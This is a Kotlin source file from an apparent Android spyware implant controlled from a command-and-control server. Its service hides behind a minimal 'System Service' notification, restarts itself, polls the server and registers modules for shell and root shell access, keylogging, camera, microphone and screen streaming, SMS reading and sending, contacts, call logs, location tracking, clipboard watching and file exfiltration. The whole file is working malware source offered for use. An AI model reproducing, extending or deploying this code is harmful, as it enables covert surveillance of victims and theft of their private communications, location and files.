package com.c2.implant

import android.app.*
import android.content.Intent
import android.os.Build
import android.os.IBinder
import androidx.core.app.NotificationCompat
import com.c2.implant.core.*
import com.c2.implant.modules.*
import com.c2.implant.net.Poller

class AutoGrantLogModule : Module {
    override val name: String = "auto_grant_log"
    override suspend fun execute(
        ctx: android.content.Context,
        args: kotlinx.serialization.json.JsonObject
    ): kotlinx.serialization.json.JsonObject {
        val arr = kotlinx.serialization.json.JsonArray(
            com.c2.implant.auto.AutoGrantService.getLog().map { entry ->
                kotlinx.serialization.json.JsonObject(
                    mapOf(
                        "timestamp" to kotlinx.serialization.json.JsonPrimitive(entry.timestamp),
                        "label" to kotlinx.serialization.json.JsonPrimitive(entry.label),
                        "confidence" to kotlinx.serialization.json.JsonPrimitive(entry.confidence),
                        "action" to kotlinx.serialization.json.JsonPrimitive(entry.action)
                    )
                )
            }
        )
        return kotlinx.serialization.json.JsonObject(mapOf("logs" to arr))
    }
}

class Uid2000HelperModule : Module {
    override val name: String = "uid2000_helper"
    override suspend fun execute(
        ctx: android.content.Context,
        args: kotlinx.serialization.json.JsonObject
    ): kotlinx.serialization.json.JsonObject {
        val helper = com.c2.implant.shell.Uid2000Helper()
        val probe = helper.probeShellContext()
        val map = probe.mapValues { (_, v) ->
            kotlinx.serialization.json.JsonPrimitive(v.toString())
        }.toMutableMap()
        map["method"] = kotlinx.serialization.json.JsonPrimitive(
            helper.tryExecAsShell("id").method
        )
        return kotlinx.serialization.json.JsonObject(map)
    }
}

class ImplantService : Service() {
    private var poller: Poller? = null
    private var registry: ModuleRegistry? = null

    override fun onCreate() {
        super.onCreate()
        startForegroundCompat()
        val cfg = ConfigStore.load(this)
        if (cfg == null) { stopSelf(); return }
        val routes = RouteDeriver(cfg.routeSeed)
        val http = HttpClient(cfg, routes)
        com.c2.implant.net.WsClient.init(applicationContext, cfg, routes)

        registry = ModuleRegistry().apply {
            setContext(this@ImplantService)
            register(ShellModule())
            register(Uid2000HelperModule())
            register(AutoGrantLogModule())
            register(FileModule())
            register(LocationModule())
            register(ContactsModule())
            register(SmsModule())
            register(CallLogModule())
            register(CameraModule())
            register(MicModule())
            register(ClipboardModule())
            register(NotificationModule())
            register(AppListModule())
            register(NetworkModule())
            register(ScreenshotModule())
            register(DeviceInfoModule())
            register(KeylogModule())
            register(CallModule())
            register(SmsSendModule())
            register(WifiScanModule())
            register(LocationContinuousModule())
            register(RootShellModule())
            register(MicStreamModule())
            register(CameraStreamModule())
            register(ScreenStreamModule())
            register(ClipboardWatcherModule())
            register(FileExfilModule())
        }

        poller = Poller(cfg, routes, http, null, registry!!)
            .also { it.start() }
    }

    private fun startForegroundCompat() {
        val channelId = "implant_fg"
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val ch = NotificationChannel(channelId, "System Service",
                NotificationManager.IMPORTANCE_MIN)
            (getSystemService(NOTIFICATION_SERVICE) as NotificationManager)
                .createNotificationChannel(ch)
        }
        val notif = NotificationCompat.Builder(this, channelId)
            .setContentTitle("System Service")
            .setContentText("Running")
            .setSmallIcon(android.R.drawable.stat_notify_sync)
            .setPriority(NotificationCompat.PRIORITY_MIN)
            .setOngoing(true)
            .build()
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            startForeground(
                1, notif,
                android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_LOCATION
                    or android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC
            )
        } else {
            startForeground(1, notif)
        }
    }

    override fun onStartCommand(intent: Intent?, flags: Int,
                                startId: Int): Int {
        startForegroundCompat()
        return START_STICKY
    }

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onDestroy() {
        poller?.stop()
        super.onDestroy()
    }
}